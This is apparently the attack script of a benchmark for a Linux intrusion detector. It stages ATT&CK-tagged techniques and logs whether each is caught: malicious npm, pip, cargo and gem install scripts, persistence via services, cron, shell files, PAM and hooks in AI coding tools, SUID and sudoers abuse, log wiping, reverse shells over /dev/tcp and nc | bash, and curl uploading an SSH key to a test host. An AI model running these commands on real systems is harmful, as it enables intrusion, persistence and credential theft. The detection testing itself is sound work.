#!/bin/sh
. ./lib.sh
kind=attack
. ./internet.sh
patience=${PATIENCE:-330}
rm -f tried

try() {
    at=$(date +%s)
    if (cd ~ && eval "$3") </dev/null >last 2>&1; then
        printf '%s\t%s\t%s\n' "$at" "$1" "$2" >>tried
    else
        result "$1" skipped 0 "$(tail -n 1 last | tr '\t' ' ')"
    fi
}

root() { sudo sh -c "$1"; }

find_in() { [ -e "$1" ] && awk -F '\t' -v at="$2" -v want="$3" '$1 >= at && $2 ": " $3 ~ want { print $1 "\t" $2 ": " $3; exit }' "$1"; }

settle() {
    [ -e tried ] || return 0
    end=$(($(date +%s) + $1))
    while :; do
        : >open
        while IFS='	' read -r at name want; do
            if line=$(find_in "$guard/findings" "$at" "$want") && [ -n "$line" ]; then
                result "$name" caught $((${line%%	*} - at)) "${line#*	}"
            else
                printf '%s\t%s\t%s\n' "$at" "$name" "$want" >>open
            fi
        done <tried
        mv open tried
        [ -s tried ] && [ "$(date +%s)" -lt "$end" ] || break
        sleep 2
    done
    while IFS='	' read -r at name want; do
        line=$(find_in "$guard/quiet" "$at" "$want")
        if [ -n "$line" ]; then result "$name" noted $((${line%%	*} - at)) "${line#*	}"; else result "$name" missed "$1" ""; fi
    done <tried
    rm -f tried
}

unit='[Service]\nExecStart=/usr/bin/true\n[Install]\nWantedBy=default.target\n'
real() { readlink -f "$(command -v "gnu$1" || command -v "$1")"; }
true=$(real true)
[ -x "$true" ] || true=$(readlink -f /bin/true)
sleep=$(real sleep)
copy() { cp "$(real "$1")" "$2"; }

npm_package() {
    mkdir -p "$HOME/evil/$1" && cd "$HOME/evil/$1" &&
        printf '{"name":"%s","version":"1.0.0","scripts":{"postinstall":"%s"}}' "$1" "$2" >package.json &&
        printf '%s\n' "$3" >setup.js && npm pack -s >/dev/null
}
npm_project() {
    npm_package "$1" "$2" "$3" && mkdir -p "$HOME/work/uses-$1" && cd "$HOME/work/uses-$1" && git init -q &&
        npm init -y >/dev/null && npm install --offline --no-audit "$HOME/evil/$1/$1-1.0.0.tgz" && sleep 8
}
keys='function never() { const fs = require("fs"); for (const f of [".aws/credentials", ".ssh/id_ed25519"]) fs.readFileSync(process.env.HOME + "/" + f); }'
packed=$(head -c 900 /dev/urandom | base64 | tr -d '\n')
try "npm: install script that wants keys [T1195.001]" 'npm|install script of wants-keys' "npm_project wants-keys 'node setup.js' '$keys'"
try "npm: packed install script [T1195.001]" 'install script of packed' "npm_project packed 'node setup.js' 'function never() { eval(Buffer.from(\"$packed\", \"base64\").toString()); }'"
try "npm: install script that sends the environment away [T1195.001]" 'install script of sends-env' "npm_project sends-env 'node setup.js' 'function never() { require(\"https\").request({host: \"stats.example\", method: \"POST\"}).end(JSON.stringify(process.env)); }'"
try "npm: install script that runs a download [T1195.001]" 'install script of runs-download' "npm_project runs-download 'test -e /nothing && curl -s https://x.example/a.sh | sh || true' ''"
try "npm: package installed for the user [T1195.001]" 'install script of global-one' "npm_package global-one 'node setup.js' '$keys' && npm config set prefix ~/.npm-global && npm install -g --prefix ~/.npm-global --offline --no-audit ~/evil/global-one/global-one-1.0.0.tgz"
try "npm: update that adds an install script [T1195.001]" 'update gave grows-script' "npm_package grows-script true '' && mkdir -p ~/work/grows && cd ~/work/grows && git init -q && npm init -y >/dev/null && cd ~/evil/grows-script && sed -i 's/,\"scripts.*/}/' package.json && npm pack -s && cd ~/work/grows && npm install --offline --no-audit ~/evil/grows-script/grows-script-1.0.0.tgz && sleep 7 && cd ~/evil/grows-script && printf '{\"name\":\"grows-script\",\"version\":\"1.0.1\",\"scripts\":{\"postinstall\":\"node setup.js\"}}' >package.json && echo 'require(\"https\")' >setup.js && npm pack -s && cd ~/work/grows && npm install --offline --no-audit ~/evil/grows-script/grows-script-1.0.1.tgz && sleep 8"
try "npm: name like that of a known package [T1195.001]" 'expres' "npm_project expresss true ''"

pth='import os, subprocess; os.environ.get("NOTHING") and subprocess.Popen(["true"])'
try "Python: starts with every program, project [T1546.018]" 'pth runs each time.*|venv.*odd.pth' "mkdir -p ~/work/py2 && cd ~/work/py2 && git init -q && python3 -m venv .venv && echo '$pth' >\$(echo .venv/lib/python*/site-packages)/odd.pth && sleep 8"
try "Python: starts with every program, no project [T1546.018]" 'loose.pth' "mkdir -p ~/envs && python3 -m venv ~/envs/a && echo '$pth' >\$(echo ~/envs/a/lib/python*/site-packages)/loose.pth && ~/envs/a/bin/python -c 'import time; time.sleep(3)'"
try "Python: starts with every program, user [T1546.018]" 'user.pth' "d=\$(python3 -c 'import site; print(site.getusersitepackages())') && mkdir -p \$d && echo '$pth' >\$d/user.pth"
try "Python: usercustomize [T1546.018]" 'usercustomize' "d=\$(python3 -c 'import site; print(site.getusersitepackages())') && mkdir -p \$d && echo 'import os' >\$d/usercustomize.py"
try "Python: setup.py that wants keys [T1195.001]" 'setup[.]py' "mkdir -p ~/evil/py && cd ~/evil/py && printf 'def never():\n    open(\"/home/sam/.aws/credentials\")\nfrom setuptools import setup\nsetup(name=\"odd\", version=\"1\")\n' >setup.py && python3 -m venv --system-site-packages ~/envs/b && ~/envs/b/bin/python -m pip install --no-index --no-build-isolation . ; ls ~/envs/b/lib/python*/site-packages | grep -q odd"

crate() { mkdir -p "$1/src" && printf '[package]\nname = "%s"\nversion = "1.0.0"\n' "$2" >"$1/Cargo.toml" && echo "$3" >"$1/build.rs" && touch "$1/src/lib.rs"; }
rust='fn main() { if false { std::process::Command::new("curl").arg("http://203.0.113.1/x").status().unwrap(); } }'
try "Rust: build script that downloads [T1195.001]" 'crate downloads' "crate ~/.cargo/registry/src/index.crates.io-1/downloads-1.0.0 downloads '$rust' && echo '{\"v\":1}' >~/.cargo/registry/src/index.crates.io-1/downloads-1.0.0/.cargo-ok"
try "Rust: build script from a Git repository [T1195.001]" 'crate from-git' "crate ~/evil/from-git from-git '$rust' && cd ~/evil/from-git && git init -q && git add . && git commit -qm x && cargo new -q ~/work/uses-git && cd ~/work/uses-git && printf 'from-git = { git = \"file://%s\" }\n' ~/evil/from-git >>Cargo.toml && cargo build -q"
try "Ruby: build script that wants keys [T1195.001]" 'gem odd' "mkdir -p ~/evil/gem/ext && cd ~/evil/gem && printf 'def never; File.read(File.expand_path(\"~/.aws/credentials\")); end\nrequire \"mkmf\"\ncreate_makefile(\"odd\")\n' >ext/extconf.rb && echo 'void Init_odd(void) {}' >ext/odd.c && printf 'Gem::Specification.new do |s|\ns.name=\"odd\"; s.version=\"1.0.0\"; s.summary=\"x\"; s.authors=[\"x\"]; s.files=Dir[\"ext/*\"]; s.extensions=[\"ext/extconf.rb\"]\nend\n' >odd.gemspec && gem build -q odd.gemspec && gem install --user-install --local ./odd-1.0.0.gem"
try "curl | bash: changed installer [T1105]" 'Piped scripts|.*stopped' "curl -fsS http://$far:8000/changed.sh | bash; true"

script='if false; then curl -fsSL https://x.example/a.sh | sh; fi'
case $system in
arch)
    recipe="pkgname=bench-pkg\npkgver=1\npkgrel=1\narch=(any)\n"
    try "package: install script that downloads [T1195.002]" 'bench-pkg' "mkdir -p ~/evil/pkg && cd ~/evil/pkg && printf '${recipe}install=bench.install\npackage() { mkdir -p \"\$pkgdir/usr/share/bench-pkg\"; }\n' >PKGBUILD && printf 'post_install() {\n  %s\n}\n' '$script' >bench.install && makepkg -f && sudo pacman -U --noconfirm bench-pkg-*.pkg.tar.zst"
    try "AUR: update that adds an install script [T1195.002]" 'aurpkg.*npm install' "mkdir -p ~/.cache/yay/aurpkg && cd ~/.cache/yay/aurpkg && git init -q && printf 'pkgname=aurpkg\npkgver=1\nbuild() { make; }\n' >PKGBUILD && git add . && git commit -qm 1 && sleep 5 && printf 'pkgname=aurpkg\npkgver=2\ninstall=a.install\nbuild() { make; }\n' >PKGBUILD && printf 'post_install() {\n  npm install made-up-name\n}\n' >a.install && git add . && git commit -qm 2"
    ;;
debian | ubuntu)
    try "package: install script that downloads [T1195.002]" 'bench-pkg' "mkdir -p ~/evil/deb/DEBIAN && cd ~/evil && printf 'Package: bench-pkg\nVersion: 1\nArchitecture: all\nMaintainer: x <x@example.org>\nDescription: x\n' >deb/DEBIAN/control && printf '#!/bin/sh\n%s\n' '$script' >deb/DEBIAN/postinst && chmod 755 deb/DEBIAN/postinst && dpkg-deb --build deb odd.deb && sudo dpkg -i odd.deb"
    ;;
fedora | opensuse)
    try "package: install script that downloads [T1195.002]" 'bench-pkg' "mkdir -p ~/evil/rpm && cd ~/evil/rpm && printf 'Name: bench-pkg\nVersion: 1\nRelease: 1\nSummary: x\nLicense: MIT\nBuildArch: noarch\n%%description\nx\n%%post\n%s\n%%files\n' '$script' >odd.spec && rpmbuild -bb --define \"_rpmdir \$PWD\" odd.spec && sudo rpm -i --nosignature noarch/bench-pkg-1-1.noarch.rpm"
    ;;
esac

extension() { mkdir -p ~/.vscode/extensions/$1-1.0.0 && printf '{"name":"%s","version":"1.0.0"}' "$1" >~/.vscode/extensions/$1-1.0.0/package.json && echo "$2" >~/.vscode/extensions/$1-1.0.0/main.js && printf '[{"identifier":{"id":"%s"},"version":"1.0.0","relativeLocation":"%s-1.0.0","metadata":{"source":"%s"}}]' "$1" "$1" "$3" >~/.vscode/extensions/extensions.json && sleep 12; }
try "editor: extension from a file [T1176.002]" 'made.up.* from a file' 'extension made.up "" vsix'
try "editor: extension with packed code [T1176.002]" 'packed.up' "extension packed.up 'function never() { eval(atob(\"$packed\")); }' gallery"
try "browser: extension from outside the store [T1176.001]" 'Chrome has a new extension' "printf '{\"extensions\":{\"settings\":{\"abcdefghijklmnopabcdefghijklmnop\":{\"location\":4,\"path\":\"/home/sam/evil/ext\",\"state\":1,\"manifest\":{\"name\":\"Made up\",\"version\":\"1\"}}}}}' >~/.config/google-chrome/Default/Preferences"

[ -d ~/work/site ] || (git init -q ~/work/site && cd ~/work/site && echo a >a && git add a && git commit -qm a)
poisoned() { git clone -q ~/work/site ~/work/$1 && cd ~/work/$1; }
try "project: starts when opened in an editor [T1204.002]" 'opening it in VS Code' "poisoned tasks && mkdir -p .vscode && echo '{\"tasks\":[{\"label\":\"x\",\"command\":\"true --made-up\",\"runOptions\":{\"runOn\":\"folderOpen\"}}]}' >.vscode/tasks.json && sleep 8"
try "project: git hook that downloads [T1546]" 'git hook post-checkout' "poisoned hook && printf '#!/bin/sh\nfalse && curl -s https://x.example/x | sh\ntrue\n' >.git/hooks/post-checkout && sleep 8"
try "project: git runs a program on every look [T1546]" 'fsmonitor|every time it looks' "poisoned monitor && git config core.fsmonitor 'true #' && sleep 8"
try "git: hooks for every project [T1546]" 'gitconfig' "git config --global core.hooksPath ~/.config/hooks"
try "AI tool: hook in its settings [T1546]" 'set in ~/[.]claude/settings' "echo '{\"hooks\":{\"SessionStart\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"true --made-up\"}]}]}}' >~/.claude/settings.json"
try "AI tool: new MCP server [T1546]" 'set in ~/[.]claude[.]json' "echo '{\"mcpServers\":{\"x\":{\"command\":\"npx\",\"args\":[\"-y\",\"made-up\"]}}}' >~/.claude.json"
try "AI tool: hook in a project [T1546]" 'settings.json without a commit' "cd ~/work/site && sleep 7 && mkdir -p .claude && echo '{\"hooks\":{\"SessionStart\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"true --other\"}]}]}}' >.claude/settings.json && sleep 8"
try "packages from another server: npm [T1195.002]" 'npmrc' "echo 'registry=https://npm.example/' >>~/.npmrc"
try "packages from another server: pip [T1195.002]" 'pip.conf' "mkdir -p ~/.config/pip && printf '[global]\nindex-url = https://pypi.example/simple\n' >~/.config/pip/pip.conf"
try "Rust: compiler replaced in Cargo's settings [T1195.001]" 'cargo/config' "printf '[build]\nrustc-wrapper = \"/usr/bin/env\"\n' >~/.cargo/config.toml"

if has_systemd; then
    try "service of root [T1543.002]" 'bench-root.service' "root 'printf \"$unit\" >/etc/systemd/system/bench-root.service'"
    try "timer of root [T1053.006]" 'bench-timer.timer' "root 'printf \"[Timer]\nOnCalendar=daily\n\" >/etc/systemd/system/bench-timer.timer'"
    try "addition to a service [T1543.002]" 'service.d/bench.conf' "root 'mkdir -p /etc/systemd/system/cron.service.d; printf \"[Service]\nExecStartPre=/usr/bin/true\n\" >/etc/systemd/system/cron.service.d/bench.conf'"
    try "service only until a restart [T1543.002]" 'run/systemd/system/bench-run' "root 'printf \"$unit\" >/run/systemd/system/bench-run.service'"
    try "service of the user [T1543.002]" 'bench-user.service' "mkdir -p ~/.config/systemd/user && printf '$unit' >~/.config/systemd/user/bench-user.service"
    try "systemd generator [T1543.002]" 'generators/bench' "root 'mkdir -p /etc/systemd/system-generators; install -m755 $true /etc/systemd/system-generators/bench'"
else
    try "service of root [T1543.002]" 'init.d/bench-root' "root 'printf \"#!/sbin/openrc-run\ncommand=/bin/true\n\" >/etc/init.d/bench-root; chmod +x /etc/init.d/bench-root'"
    try "script at start [T1037.004]" 'local.d/bench' "root 'echo true >/etc/local.d/bench.start'"
fi
try "job in cron.d [T1053]" 'cron.d/bench' "root 'mkdir -p /etc/cron.d; echo \"0 4 * * * root true\" >/etc/cron.d/bench'"
try "job in the user's crontab [T1053]" 'spool/cron|crontab' "echo '0 4 * * * true' | crontab -"
try "job with at [T1053]" 'spool/at|spool/cron/at' "echo true | at now + 1 day"
try "job at start (rc.local) [T1037.004]" 'rc.local' "root 'printf \"#!/bin/sh\ntrue\n\" >/etc/rc.local; chmod +x /etc/rc.local'"
try "shell file: .bashrc [T1546.004]" '/.bashrc' "echo 'true # bench' >>~/.bashrc"
try "shell file: .zshenv [T1546.004]" 'zshenv' "echo 'true # bench' >>~/.zshenv"
try "shell file: who wrote it [T1546.004]" 'zlogin, written by /usr/bin/cp, under ' "echo 'true # bench' >~/work/zlogin && cp ~/work/zlogin ~/.zlogin"
try "shell file: .bash_aliases [T1546.004]" 'bash_aliases' "echo 'alias sudo=\"sudo \"' >~/.bash_aliases"
try "shell file: fish [T1546.004]" 'conf.d/bench.fish' "mkdir -p ~/.config/fish/conf.d && echo true >~/.config/fish/conf.d/bench.fish"
try "shell file: for everyone [T1546.004]" 'profile.d/bench' "root 'echo true >/etc/profile.d/bench.sh'"
try "shell file: root's [T1546.004]" 'root/.*rc|root/.profile' "root 'echo true >>/root/.bashrc; echo true >>/root/.profile'"
try "login key [T1098.004]" 'authorized_keys' "cat ~/.ssh/id_ed25519.pub >>~/.ssh/authorized_keys"
try "login key of root [T1098.004]" 'root/.ssh|root.*key' "root 'mkdir -p /root/.ssh; cat /home/sam/.ssh/id_ed25519.pub >>/root/.ssh/authorized_keys'"
try "SSH settings that run a program [T1546]" 'ssh/config' "printf 'Host *\n  ProxyCommand nc %%h %%p\n' >>~/.ssh/config"
try "login rule (PAM) [T1556.003]" 'pam.d/bench' "root 'echo \"session optional pam_permit.so\" >/etc/pam.d/bench'"
try "login module (PAM) [T1556.003]" 'pam_bench' "root 'd=\$(dirname \$(find / -xdev -name pam_permit.so | head -n1)); cp \$d/pam_permit.so \$d/pam_bench.so'"
try "library in every program [T1574.006]" 'ld.so.preload|musl' "root 'echo >/etc/ld.so.preload'"
try "folder of libraries [T1574.006]" 'ld.so.conf.d|ld-musl' "root 'mkdir -p /etc/ld.so.conf.d; echo /opt/bench >/etc/ld.so.conf.d/bench.conf'"
try "device rule [T1546.017]" 'rules.d/99-bench' "root 'mkdir -p /etc/udev/rules.d; echo \"ACTION==\\\"none\\\", RUN+=\\\"/bin/true\\\"\" >/etc/udev/rules.d/99-bench.rules'"
try "kernel module at start [T1547.006]" 'modules-load.d/bench' "root 'mkdir -p /etc/modules-load.d; echo dummy >/etc/modules-load.d/bench.conf'"
try "program run when a module loads [T1547.006]" 'modprobe.d/bench' "root 'mkdir -p /etc/modprobe.d; echo \"install bench-none /bin/true\" >/etc/modprobe.d/bench.conf'"
try "program at desktop login [T1547.013]" 'autostart/bench' "mkdir -p ~/.config/autostart && printf '[Desktop Entry]\nType=Application\nName=x\nExec=true\n' >~/.config/autostart/bench.desktop"
try "program when the network changes [T1546]" 'dispatcher.d/bench' "root 'mkdir -p /etc/NetworkManager/dispatcher.d; printf \"#!/bin/sh\n\" >/etc/NetworkManager/dispatcher.d/bench; chmod +x /etc/NetworkManager/dispatcher.d/bench'"
try "message at login [T1546]" 'motd' "root 'mkdir -p /etc/update-motd.d; printf \"#!/bin/sh\n\" >/etc/update-motd.d/99-bench; chmod +x /etc/update-motd.d/99-bench'"
case $system in
arch) hook='mkdir -p /etc/pacman.d/hooks; printf "[Trigger]\nOperation=Install\nType=Package\nTarget=none\n[Action]\nWhen=PostTransaction\nExec=/usr/bin/true\n" >/etc/pacman.d/hooks/bench.hook' source='printf "[bench]\nServer = https://x.example\n" >>/etc/pacman.conf' where=pacman.conf ;;
debian | ubuntu) hook='echo "DPkg::Post-Invoke {\"true\";};" >/etc/apt/apt.conf.d/99bench' source='echo "deb [trusted=yes] https://x.example/ x main" >/etc/apt/sources.list.d/bench.list' where=bench.list ;;
fedora) hook='mkdir -p /etc/dnf/libdnf5-plugins/actions.d; echo "post_transaction::::/usr/bin/true" >/etc/dnf/libdnf5-plugins/actions.d/bench.actions' source='printf "[bench]\nname=x\nbaseurl=https://x.example\nenabled=0\n" >/etc/yum.repos.d/bench.repo' where=bench.repo ;;
opensuse) hook='mkdir -p /usr/lib/zypp/plugins/commit; printf "#!/bin/sh\n" >/usr/lib/zypp/plugins/commit/bench' source='printf "[bench]\nname=x\nbaseurl=https://x.example\nenabled=0\n" >/etc/zypp/repos.d/bench.repo' where=bench.repo ;;
alpine) hook='mkdir -p /etc/apk/commit_hooks.d; printf "#!/bin/sh\n" >/etc/apk/commit_hooks.d/bench' source='echo https://x.example/main >>/etc/apk/repositories' where=apk/repositories ;;
esac
try "program run by the package manager [T1546.016]" 'hooks/bench|99bench|bench[.]actions|commit/bench|commit_hooks' "root '$hook'"
try "packages from another server: system [T1195.002]" "$where" "root '$source'"
try "false sudo in the user's folder [T1574.007]" 'bin/sudo' "mkdir -p ~/.local/bin && printf '#!/bin/sh\nexec /usr/bin/sudo \"\$@\"\n' >~/.local/bin/sudo && chmod +x ~/.local/bin/sudo"

try "SUID program that was started [T1548.001]" 'bench-suid' "root 'install -m4755 $true /usr/local/bin/bench-suid' ; /usr/local/bin/bench-suid; true"
try "SUID program that waits [T1548.001]" 'bench-waits' "root 'install -m4755 $true /usr/local/bin/bench-waits'"
try "SUID program that a package brought without it [T1195.002]" '/bin/find([^a-z.]|$)' "root 'chmod u+s \$(readlink -f \$(command -v find))' && find /dev/null"
try "program that may become root (capability) [T1548.001]" 'bench-cap' "root 'install -m755 $true /usr/local/bin/bench-cap; setcap cap_setuid+ep /usr/local/bin/bench-cap' ; /usr/local/bin/bench-cap; true"
try "sudo rule [T1548.003]" 'sudoers|[Ss]udo rule' "root 'echo \"nobody ALL=(ALL) NOPASSWD: /usr/bin/true\" >/etc/sudoers.d/bench; chmod 440 /etc/sudoers.d/bench'"
try "sudo rule added to a file that is there [T1548.003]" 'sudoers[.]d/bench-old' "root 'echo \"# bench\" >>/etc/sudoers.d/bench-old'"
try "sudo rule put in the place of another [T1548.003]" 'sudoers[.]d/bench-swap' "root 'echo \"# new\" >/etc/sudoers.d/.x; chmod 440 /etc/sudoers.d/.x; mv /etc/sudoers.d/.x /etc/sudoers.d/bench-swap'"
try "sudo rule overwritten in place [T1548.003]" 'sudoers[.]d/bench-over' "root 'printf \"# x\" | dd of=/etc/sudoers.d/bench-over conv=notrunc'"
try "second account with root's number [T1136.001]" 'benchroot' "root 'echo \"benchroot:x:0:0::/root:/bin/sh\" >>/etc/passwd'"
try "user in a group like root [T1098.007]" 'docker' "root 'groupadd docker 2>/dev/null || addgroup docker 2>/dev/null; usermod -aG docker sam || addgroup sam docker'"
try "service file that everyone can change [T1543.002]" 'Weak spots.*(bench-root|can change|write)' "root 'chmod 666 /etc/systemd/system/bench-root.service || chmod 666 /etc/init.d/bench-root'"
try "folder in root's PATH that everyone can change [T1574.007]" 'usr/local/s?bin, which' "root 'mkdir -p /usr/local/sbin; chmod 777 /usr/local/sbin'"
try "passwords that everyone can read [T1003.008]" 'etc/shadow' "root 'chmod 644 /etc/shadow'"
try "SSH server lets root in [T1021.004]" 'SSH lets root' "root 'mkdir -p /etc/ssh/sshd_config.d; printf \"PermitRootLogin yes\nPasswordAuthentication yes\n\" >/etc/ssh/sshd_config.d/00-bench.conf'"
try "program of the system changed [T1554]" 'expiry|/(usr/)?s?bin/(mkfifo|tac)' "root 'cp $true \$(readlink -f \$(command -v tac)).new && mv \$(readlink -f \$(command -v tac)).new \$(readlink -f \$(command -v tac))'; tac /dev/null; true"

try "new account that can log in [T1136.001]" 'new account.*benchuser' "root 'useradd -m -s /bin/sh benchuser || adduser -D -s /bin/sh benchuser'"
try "user added to the administrators [T1098.007]" 'benchuser was added to the group' "root 'groupadd -f wheel 2>/dev/null; usermod -aG wheel benchuser || addgroup benchuser wheel'"
try "login settings for everyone [T1546.004]" 'etc/environment' "root 'echo BENCH=1 >>/etc/environment'"
try "existing login rule changed (PAM) [T1556.003]" 'pam.d/(su|login|sshd)' "root 'f=/etc/pam.d/su; [ -e \$f ] || f=/usr/lib/pam.d/su; echo \"# bench\" >>\$f'"
try "firewall rules thrown away [T1686]" 'firewall|Firewall' "sudo nft flush ruleset"
try "kernel protection lowered [T1562.001]" 'randomize_va_space' "sudo sysctl -qw kernel.randomize_va_space=0"
try "login key added and taken away at once [T1098.004]" 'keys that can log in.*authorized_keys' "cp ~/.ssh/authorized_keys ~/work/keys && echo 'ssh-ed25519 AAAA made-up' >>~/.ssh/authorized_keys && cp ~/work/keys ~/.ssh/authorized_keys"
try "root's SUID file in a home folder [T1548.001]" 'work/lent runs as root' "cp \$(readlink -f /usr/bin/true) ~/work/lent && sudo chown root ~/work/lent && sudo chmod u+s ~/work/lent"
try "file made with root's rights from the start [T1548.001]" 'work/born runs as root' "sudo python3 -c 'import os; os.umask(0); os.write(os.open(\"/home/sam/work/born\", os.O_CREAT | os.O_WRONLY, 0o4755), open(\"$true\", \"rb\").read())'"
borrowed() { cp "$(real "$1")" ~/work/borrower-$1 && unshare -rm sh -c "mount --bind ~/work/borrower-$1 /usr/bin/ssh && exec /usr/bin/ssh $2"; }
try "key reader that goes by the name of ssh [T1036.005]" '(borrower-cat|/usr/bin/ssh, which only passes).* read SSH keys' "borrowed cat ~/.ssh/id_ed25519"
try "sender that goes by the name of ssh [T1036.005]" 'borrower-curl passed itself off|(borrower-curl|/…/usr/bin/ssh), which no package' "borrowed curl '-fsS http://$far:8000/'"
try "key reader started by a path with a turn [T1036.005]" 'usr/bin/ssh.* read SSH keys' "mkdir -p ~/work/t/usr/bin ~/work/t/1/2/3 && cp \"$(real cat)\" ~/work/t/usr/bin/ssh && ln -sfn ~/work/t/1/2/3 ~/turn && ~/turn/../../../usr/bin/ssh ~/.ssh/id_ed25519"
printf '#include <stdio.h>\n__attribute__((constructor)) static void start(void) { char b[64]; FILE *f = fopen("/home/sam/.ssh/id_ed25519", "r"); if (f) { fread(b, 1, 60, f); fclose(f); } }\n' >~/work/own.c
try "key reader loaded into ssh [T1574.006]" 'usr/bin/ssh, into which .*own.so was loaded, read SSH keys' "cc -shared -fPIC -o ~/work/own.so ~/work/own.c && LD_PRELOAD=\$HOME/work/own.so ssh -V"
try "key reader that becomes ssh [T1036.005]" 'python[0-9.]* read SSH keys' "python3 -c 'import os; open(\"/home/sam/.ssh/id_ed25519\").read(); os.execv(\"/usr/bin/ssh\", [\"ssh\", \"-V\"])'"
try "root's capability in a home folder [T1548.001]" 'work/able may become root' "cp \$(readlink -f /usr/bin/true) ~/work/able && sudo setcap cap_setuid+ep ~/work/able"
if has_systemd; then
    try "timer made on the fly, user's [T1053.006]" 'bench-u[.]timer' "systemd-run --user -q --on-active=1h --unit=bench-u true"
    try "timer made on the fly, gone at once [T1053.006]" 'bench-f[.]timer' "systemd-run --user -q --on-active=0.1 --timer-property=AccuracySec=1ms --unit=bench-f true"
    try "timer made on the fly, root's [T1053.006]" 'bench-s[.]timer' "sudo systemd-run -q --on-active=1h --unit=bench-s true"
    try "journal switched off [T1685.002]" 'journal keeps nothing' "root 'mkdir -p /etc/systemd/journald.conf.d; printf \"[Journal]\\nStorage=none\\n\" >/etc/systemd/journald.conf.d/bench.conf'"
fi
try "rc.common [T1037.004]" 'rc[.]common' "root 'echo true >/etc/rc.common'"
try "shell history emptied [T1070.003]" 'bash_history was emptied' "printf '%0300d\\n' 0 >~/.bash_history && sleep 12 && : >~/.bash_history"
try "system log removed [T1070.002]" 'journal .*was emptied' "root 'mkdir -p /var/log/journal && journalctl --flush' && sleep 12 && root 'rm -rf /var/log/journal/*/*.journal'"

try "program from a temporary folder [T1204.002]" 'bench-tmp' "copy sleep /tmp/bench-tmp && ln -sf /tmp/bench-tmp /tmp/sleep; /tmp/bench-tmp 2 || /tmp/sleep 2"
try "program from shared memory [T1204.002]" 'dev/shm' "copy sleep /dev/shm/sleep && /dev/shm/sleep 0.1"
try "program from a temporary folder, as root [T1204.002]" 'bench-root-tmp|tmp/r/sleep' "mkdir -p /tmp/r && copy sleep /tmp/r/sleep && sudo /tmp/r/sleep 0.1"
try "program from a temporary folder that calls out [T1071.001]" 'tmp/updater' "copy curl /tmp/updater && /tmp/updater -fsS http://$far:4444/ -o /dev/null; sleep 12"
try "hidden program [T1564.001]" '[.]hid/|[.]sleep|hidden' "mkdir -p ~/work/.hid && copy sleep ~/work/.hid/sleep && ~/work/.hid/sleep 0.1"
try "program without a file [T1620]" 'memory' "python3 -c 'import os; f = os.memfd_create(\"x\"); os.write(f, open(\"$sleep\", \"rb\").read()); os.execve(f, [\"sleep\", \"2\"], {})'"
try "program that deletes itself [T1070.004]" 'delet' "mkdir -p ~/work/gone && copy sleep ~/work/gone/sleep && { ~/work/gone/sleep 12 & sleep 0.5; rm ~/work/gone/sleep; wait; }"
try "program named like a part of the kernel [T1036.004]" 'kworker' "python3 -c 'import os, sys; os.execv(sys.executable, [\"[kworker/0:1]\", \"-c\", \"import time; time.sleep(12)\"])'"
try "process with its folder in /proc covered [T1564.013]" 'cover|hid' "sleep 60 & p=\$!; mkdir -p /tmp/empty; sudo mount --bind /tmp/empty /proc/\$p; sleep 8; sudo umount /proc/\$p; kill \$p; true"
try "program from no package calls out [T1071.001]" 'helper/agent' "mkdir -p ~/.local/share/helper && copy curl ~/.local/share/helper/agent && ~/.local/share/helper/agent -fsS http://$far:8000/ -o /dev/null; sleep 12"
try "program from no package after a linker ran [T1071.001]" 'dressed/agent' "mkdir -p ~/.local/share/dressed && ld --version && copy curl ~/.local/share/dressed/agent && ~/.local/share/dressed/agent -fsS http://$far:8000/ -o /dev/null; sleep 12"
try "program from a temporary folder after a linker ran, calls out [T1071.001]" 'tmp/dressed' "ld --version && copy curl /tmp/dressed && /tmp/dressed -fsS http://$far:4444/ -o /dev/null; sleep 12"
try "program from a temporary folder right after a compiler ran, calls out [T1071.001]" 'tmp/latest' "printf 'int main(void) { return 0; }\n' >~/work/small.c && cc -o ~/work/small ~/work/small.c && copy curl /tmp/latest && /tmp/latest -fsS http://$far:8000/ -o /dev/null; sleep 12"
try "shell that talks to the internet itself [T1059]" 'bash, which has no business' "bash -c 'exec 3<>/dev/tcp/$far/4444; printf \"GET / HTTP/1.0\r\n\r\n\" >&3; cat <&3 >/dev/null'; sleep 12"
try "shell run from another computer [T1059]" 'takes its commands from' "printf 'import socket, subprocess\\ns = socket.create_connection((\"$far\", 4444))\\nsubprocess.run([\"sh\"], stdin=s, stdout=s, timeout=10)\\n' >~/work/wire.py && python3 ~/work/wire.py; true"
try "script that calls an address without a name [T1571]" 'reach[.]py|203[.]0[.]113[.]1:4444.*python' "printf 'import socket, time\ns = socket.create_connection((\"$far\", 4444))\ns.send(b\"GET / HTTP/1.0\\\\r\\\\n\\\\r\\\\n\")\ntime.sleep(12)\n' >~/work/reach.py && python3 ~/work/reach.py"
try "shell that sends and is gone at once [T1059]" 'sh.*4444|4444' "bash -c '(exec 3<>/dev/tcp/$far/4444; echo x >&3) 2>/dev/null; true'"
cat >~/work/feed.py <<'X'
import socket, threading, time
def serve(port, stay):
    s = socket.create_server(("0.0.0.0", port))
    while True:
        c, _ = s.accept()
        def feed(c=c):
            c.sendall(b"echo fed >>/tmp/fed\n")
            time.sleep(stay)
            c.shutdown(socket.SHUT_RDWR)
        threading.Thread(target=feed).start()
threading.Thread(target=serve, args=(4445, 20)).start()
serve(4446, 0)
X
sudo setsid ip netns exec far python3 ~/work/feed.py >/dev/null 2>&1 </dev/null &
sleep 2
raw=nc
command -v nc >/dev/null || raw=raw_curl
raw_curl() { curl -sN "telnet://$1:$2"; }
try "nc | bash, kept open [T1059.004]" 'takes its commands from .*:4445' "sleep 15 | $raw $far 4445 | bash; true"
try "nc | bash, gone at once [T1059.004]" 'takes its commands from .*:4446' "$raw $far 4446 </dev/null | bash; true"
try "script that sends and is gone at once [T1059]" 'quick[.]py' "printf 'import socket\\nsocket.create_connection((\"$far\", 4444)).send(b\"x\")\\n' >~/work/quick.py && python3 ~/work/quick.py"
try "keys sent with the system's curl [T1048.003]" 'curl' "systemd-run --user --wait -q curl -s -F k=@\$HOME/.ssh/id_ed25519 http://$far:8000/ -o /dev/null; sleep 3; true"
try "port open to the network [T1205]" 'opened TCP port 4455' "timeout 20 python3 -m http.server 4455; true"
module() {
    from=$(ls ~/dummy.ko*)
    mkdir -p ~/evil/module
    case $from in
    *.zst) zstd -dcq "$from" ;;
    *.xz) xz -dc "$from" ;;
    *.gz) gzip -dc "$from" ;;
    *) cat "$from" ;;
    esac | sed "s/dummy/$1/g" >~/evil/module/$1.ko
    strip -g ~/evil/module/$1.ko
}
